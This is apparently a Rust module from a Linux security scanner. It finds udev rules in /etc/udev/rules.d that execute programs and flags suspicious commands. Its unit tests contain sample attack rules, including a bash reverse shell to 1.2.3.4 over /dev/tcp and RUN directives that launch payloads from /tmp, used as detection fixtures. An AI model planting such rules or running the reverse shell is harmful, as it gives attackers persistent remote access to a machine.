//! udev rules that execute programs.
//!
//! A udev rule can run a command whenever a device event fires, which an
//! attacker can trigger on demand. Distribution rules under `/lib` and
//! `/usr/lib` use `RUN+=` heavily and legitimately, so only admin-managed
//! rules in `/etc/udev/rules.d` are reported, and only when what they run
//! looks wrong.

use std::path::{Path, PathBuf};

use crate::core::scan::{
    effective_line, read_text_files, references_untrusted_dir, suspicious_matches,
};
use crate::core::{Action, DefenderContext, Finding, Result, Severity};

/// Admin-managed rules. Distribution directories are deliberately excluded.
const RULES_DIR: &str = "/etc/udev/rules.d";

/// A udev rule that executes a program on a device event.
pub struct Rule {
    /// Rules file the rule appears in.
    pub file: PathBuf,
    /// The full rule.
    pub line: String,
    /// The command it runs.
    pub command: String,
    /// Why the command looks dangerous; empty if nothing matched.
    pub reasons: Vec<&'static str>,
}

/// Report admin-managed udev rules that execute a program.
pub fn run(ctx: &DefenderContext) -> Result {
    let dir = Path::new(RULES_DIR);
    if !dir.is_dir() {
        if !ctx.in_tui() {
            println!("[✓] {} does not exist", RULES_DIR);
        }
        return Ok(());
    }

    let files = read_text_files(dir);
    ctx.debug(&format!("Read {} udev rule file(s)", files.len()));

    let mut executing = Vec::new();
    for (path, contents) in &files {
        for (line, command) in executing_rules(contents) {
            // Every program a rule runs is judged, not just the first.
            let mut reasons = suspicious_matches(&command);
            if crate::core::scan::references_volatile_dir(&command) {
                reasons.push("runs from a world-writable directory");
            } else if references_untrusted_dir(&command) {
                reasons.push("runs from a home directory");
            }
            executing.push(Rule {
                file: path.clone(),
                line,
                command,
                reasons,
            });
        }
    }

    if executing.is_empty() {
        if !ctx.in_tui() {
            println!("[✓] No udev rules in {} execute programs", RULES_DIR);
        }
        return Ok(());
    }

    let flagged = executing.iter().filter(|r| !r.reasons.is_empty()).count();

    if ctx.in_tui() {
        for rule in &executing {
            let severity = if rule.reasons.is_empty() {
                Severity::Info
            } else {
                Severity::High
            };
            ctx.emit(
                Finding::new(
                    severity,
                    "udev",
                    format!("udev rule executes: {}", rule.command),
                    format!(
                        "File: {}\nRule: {}\nCommand: {}{}",
                        rule.file.display(),
                        rule.line,
                        rule.command,
                        if rule.reasons.is_empty() {
                            String::new()
                        } else {
                            format!("\nReasons: {}", rule.reasons.join(", "))
                        }
                    ),
                )
                .with_path(rule.file.clone())
                .with_action(Action::Manual(format!(
                    "Review {} and remove the suspicious RUN+= directive",
                    rule.file.display()
                ))),
            );
        }
    } else {
        println!(
            "[+] {} rule(s) in {} execute a program, {} flagged:",
            executing.len(),
            RULES_DIR,
            flagged
        );
        for rule in &executing {
            println!("    {}", rule.file.display());
            println!("      {}", rule.line);
            println!("      runs: {}", rule.command);
            if !rule.reasons.is_empty() {
                println!("      [!] {}", rule.reasons.join(", "));
            }
        }
        println!("[!] udev rules are not auto-removed — a wrong deletion can break devices.");
    }

    Ok(())
}

/// Rules that execute something, as (full line, extracted command). A rule
/// with several `RUN` keys yields one entry per command.
fn executing_rules(contents: &str) -> Vec<(String, String)> {
    contents
        .lines()
        .filter_map(effective_line)
        .flat_map(|line| {
            extract_commands(line)
                .into_iter()
                .map(move |cmd| (line.to_string(), cmd))
        })
        .collect()
}

/// The command a rule runs, if any (first one). Kept for callers and tests;
/// see [`extract_commands`].
#[cfg(test)]
fn extract_command(line: &str) -> Option<String> {
    extract_commands(line).into_iter().next()
}

/// Every command a rule runs, from `RUN`, `RUN{program}`, `RUN{builtin}`,
/// `PROGRAM` or `IMPORT{program}` keys with `=`, `+=` or `:=`, spaces allowed
/// around the operator.
fn extract_commands(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    for part in split_rule_keys(line) {
        let part = part.trim();
        let Some(op_at) = part.find('=') else {
            continue;
        };
        let key = part[..op_at].trim_end_matches(['+', ':', '-', '!']).trim();
        let key_name = key.split('{').next().unwrap_or(key);
        let attr = key.split_once('{').map(|(_, a)| a.trim_end_matches('}'));
        let runs = match key_name {
            "RUN" => attr != Some("builtin"),
            "PROGRAM" => true,
            "IMPORT" => attr == Some("program"),
            _ => false,
        };
        // `==` / `!=` are match keys, never assignments that run anything.
        let is_match = part[op_at..].starts_with("==") || part[..op_at].ends_with('!');
        if !runs || is_match {
            continue;
        }
        let value = part[op_at + 1..].trim();
        let Some(quote) = value.chars().next().filter(|c| *c == '"' || *c == '\'') else {
            continue;
        };
        if let Some(end) = value[1..].find(quote) {
            out.push(value[1..1 + end].to_string());
        }
    }
    out
}

/// Split a rule on the commas that separate keys, ignoring commas inside
/// quoted values.
fn split_rule_keys(line: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let mut quote: Option<char> = None;
    let mut start = 0;
    for (i, c) in line.char_indices() {
        match (quote, c) {
            (None, '"' | '\'') => quote = Some(c),
            (Some(q), _) if c == q => quote = None,
            (None, ',') => {
                parts.push(&line[start..i]);
                start = i + 1;
            }
            _ => {}
        }
    }
    parts.push(&line[start..]);
    parts
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_matching_only_rule_runs_nothing() {
        let rule = r#"SUBSYSTEM=="net", ACTION=="add", NAME="eth0""#;
        assert_eq!(extract_command(rule), None);
    }

    #[test]
    fn extracts_a_run_command() {
        let rule = r#"ACTION=="add", RUN+="/usr/bin/logger device added""#;
        assert_eq!(
            extract_command(rule),
            Some("/usr/bin/logger device added".to_string())
        );
    }

    #[test]
    fn extracts_a_program_command() {
        let rule = r#"SUBSYSTEM=="block", PROGRAM="/sbin/blkid -o value""#;
        assert_eq!(
            extract_command(rule),
            Some("/sbin/blkid -o value".to_string())
        );
    }

    #[test]
    fn handles_single_quotes() {
        let rule = r#"ACTION=="add", RUN+='/tmp/payload'"#;
        assert_eq!(extract_command(rule), Some("/tmp/payload".to_string()));
    }

    #[test]
    fn a_payload_in_tmp_is_flagged() {
        let rules = r#"ACTION=="add", RUN+="/tmp/.backdoor""#;
        let found = executing_rules(rules);

        assert_eq!(found.len(), 1);
        assert!(references_untrusted_dir(&found[0].1));
    }

    #[test]
    fn a_reverse_shell_rule_is_flagged() {
        let rules = r#"ACTION=="add", RUN+="/bin/bash -c 'bash -i >& /dev/tcp/1.2.3.4/9001 0>&1'""#;
        let found = executing_rules(rules);

        assert_eq!(found.len(), 1);
        assert!(!suspicious_matches(&found[0].1).is_empty());
    }

    #[test]
    fn comments_are_ignored() {
        assert!(executing_rules("# RUN+=\"/tmp/evil\"\n").is_empty());
    }

    #[test]
    fn every_run_key_is_seen_including_program_form_and_spaces() {
        let rule = r#"ACTION=="add", RUN+="/bin/true", RUN{program} += "/tmp/.x/payload""#;
        let cmds = extract_commands(rule);
        assert_eq!(
            cmds,
            vec!["/bin/true".to_string(), "/tmp/.x/payload".to_string()]
        );
        assert!(extract_commands(r#"RUN{builtin}+="kmod load x""#).is_empty());
        assert!(extract_commands(r#"PROGRAM=="/x""#).is_empty());
    }
}
